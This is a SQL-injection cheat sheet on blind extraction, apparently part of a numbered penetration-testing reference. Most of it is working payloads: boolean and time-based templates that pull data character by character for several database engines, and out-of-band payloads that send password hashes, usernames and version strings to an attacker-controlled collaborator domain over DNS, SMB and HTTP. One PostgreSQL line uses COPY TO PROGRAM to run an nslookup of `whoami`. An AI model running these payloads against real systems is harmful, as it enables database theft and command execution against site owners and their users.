# Blind & Out-of-Band Extraction

When no rows and no errors come back, you still win — you just extract through a side
channel. This file is the mechanics of **boolean**, **time**, and **OOB** extraction and
how to make each fast. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★`.

> Channel speed: boolean (one request per bit via binary search) ≈ time (same, but each
> request costs the delay) ≫ OOB (bulk per lookup, but needs egress). Confirm manually,
> then hand the exact condition template to sqlmap/ghauri (`10`).

---

## 1. Boolean-based extraction

### The oracle
Find one condition whose TRUE/FALSE flips an *observable*: response length, a word present,
HTTP status, redirect, or render order. Lock it in with a baseline pair.
```sql
' AND 1=1-- -   → "TRUE" signature          ' AND 1=2-- -   → "FALSE" signature
```

### Extract a value, char by char (binary search) ★
7 requests per character beats 95 with `=`. For each position `n`, binary-search the ASCII
code with `>`:
```sql
' AND ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› ORDER BY id LIMIT 1),‹n›,1))>‹mid›-- -
```
Algorithm: lo=0, hi=127; `mid=(lo+hi)/2`; if TRUE → lo=mid+1 else hi=mid; repeat until
lo==hi → that's the char code. Advance `n` until the char is 0/length exceeded.

**Per-DBMS substring/ascii:**
```sql
MySQL/MSSQL  ASCII(SUBSTRING(s,n,1))        PostgreSQL  ASCII(SUBSTRING(s,n,1))
Oracle       ASCII(SUBSTR(s,n,1))           SQLite      unicode(substr(s,n,1))
```

### Supporting probes
```sql
-- length first (bounds the loop):
' AND LENGTH((SELECT ‹col› FROM ‹tbl› LIMIT 1))=‹k›-- -
-- count rows:
' AND (SELECT COUNT(*) FROM ‹tbl›)>‹k›-- -
-- existence:
' AND EXISTS(SELECT 1 FROM ‹tbl› WHERE ‹cond›)-- -
```

### When there's no boolean diff — manufacture one with errors
Turn "error vs no-error" into the boolean bit (works in `ORDER BY`/`LIMIT` where `AND/OR`
are rejected):
```sql
' AND (SELECT CASE WHEN (‹cond›) THEN 1 ELSE 1/0 END)-- -       -- FALSE → divide-by-zero
ORDER BY (SELECT CASE WHEN (‹cond›) THEN 1 ELSE 1/0 END)
```
[Synacktiv: blind error-based → boolean oracle (PostgreSQL)](https://www.synack.com/exploits-explained/blind-sql-injection-postgresql-order-by/).

---

## 2. Time-based extraction

Identical logic to boolean, but the "bit" is *did the response take ≥N seconds*. The
universal fallback when nothing — not even an error or length diff — reflects.

**Conditional-delay templates (bit = delay):**
```sql
-- MySQL
' AND IF(ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>‹mid›,SLEEP(5),0)-- -
-- PostgreSQL
'||(SELECT CASE WHEN(ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>‹mid›) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
-- MSSQL
'; IF(ASCII(SUBSTRING((SELECT TOP 1 ‹col› FROM ‹tbl›),‹n›,1))>‹mid›) WAITFOR DELAY '0:0:5'--
-- Oracle
' AND ‹mid›<(CASE WHEN(ASCII(SUBSTR((SELECT ‹col› FROM ‹tbl› WHERE rownum=1),‹n›,1))>‹mid›) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 0 END)-- -
```

**No sleep function (SQLite / locked-down):** force a heavy computation conditionally.
```sql
' AND CASE WHEN (‹cond›) THEN (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<2000000) SELECT COUNT(*) FROM c) ELSE 0 END-- -
-- MySQL heavy:  IF(‹cond›,(SELECT COUNT(*) FROM information_schema.columns A,information_schema.columns B,information_schema.columns C),0)
```

⚑ **Calibration:** pick a delay well above baseline jitter (5–10s), measure a FALSE
baseline first, and repeat flaky bits. Thread carefully — too much concurrency muddies
timings. sqlmap's `--time-sec` and statistical model handle this for you.

---

## 3. Out-of-band (OOB) extraction

Make the DB open a **new outbound connection** (DNS is best — it leaks through most egress
filters) to your collaborator, carrying data in the hostname. Confirms and extracts even
when the HTTP response channel is completely dead/asynchronous.
Use **Burp Collaborator** / **interactsh** / your own authoritative DNS logger as `‹ID›.oast.site`.

### MySQL (Windows only for DNS via UNC) ★
```sql
-- requires FILE priv and empty secure_file_priv; '\\host\share' triggers SMB→DNS
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX(password) FROM users LIMIT 1),'.‹ID›.oast.site\\abc'))-- -
' AND LOAD_FILE(CONCAT('\\\\',(SELECT @@version),'.‹ID›.oast.site\\x'))-- -
```
⚑ Linux MySQL can't do UNC DNS; fall back to time/boolean there.

### MSSQL ★
```sql
-- xp_dirtree (needs the proc enabled; very common)
'; DECLARE @d varchar(1024); SET @d='\\'+(SELECT TOP 1 CAST(password AS varchar) FROM users)+'.‹ID›.oast.site\x'; EXEC master..xp_dirtree @d--
-- alternates
'; EXEC master..xp_fileexist '\\‹data›.‹ID›.oast.site\x'--
'; SELECT * FROM fn_xe_file_target_read_file('\\‹data›.‹ID›.oast.site\x','','',null)--
```

### Oracle (richest OOB) ★
```sql
-- DNS via name resolution
' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.‹ID›.oast.site') FROM dual) IS NOT NULL-- -
-- HTTP egress
' AND (SELECT UTL_HTTP.REQUEST('http://‹ID›.oast.site/'||(SELECT user FROM dual)) FROM dual) IS NOT NULL-- -
' AND (SELECT HTTPURITYPE('http://‹ID›.oast.site/'||(SELECT user FROM dual)).GETCLOB() FROM dual) IS NOT NULL-- -
-- XXE-in-DB (works when UTL_* is revoked; low-priv) ★
' AND extractvalue(xmltype('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://'||(SELECT user FROM dual)||'.‹ID›.oast.site/">%p;]>'),'/l') IS NOT NULL-- -
```
⚑ Modern Oracle restricts network packages via ACLs (`DBMS_NETWORK_ACL_ADMIN`). Try XXE
(`extractvalue(xmltype(...))`) first — it often survives when `UTL_*` is locked.

### PostgreSQL
```sql
'; COPY (SELECT '') TO PROGRAM 'nslookup `whoami`.‹ID›.oast.site'--     (superuser → also RCE; see 07)
'||(SELECT dblink_connect('host=‹ID›.oast.site user=x dbname=x'))--     (needs dblink extension)
```

### Chunking long values over DNS
A DNS label is ≤63 chars and an FQDN ≤253; hex-encode and page the value with
`SUBSTRING(...,offset,60)`, firing one lookup per chunk, then reassemble from your DNS
logs. Keep a per-field marker in the hostname so you know which parameter paid out.

---

## 4. Choosing & combining channels

| Situation | Channel |
|---|---|
| Response length/word flips | Boolean (fastest, cheapest) |
| No visible diff, response can hang | Time |
| Response fully async / fire-and-forget / internal job | OOB |
| `ORDER BY`/`LIMIT`, no AND/OR allowed | Conditional-error boolean, or time, or OOB |
| Egress blocked, no timing signal | Boolean via error toggling only |

**Hybrid:** use OOB to confirm + grab bulk (version, user, a hash) fast, then boolean/time
for targeted follow-up where egress is flaky. Always automate the grind once the template
is proven (`10`), and keep every callback on your own host.
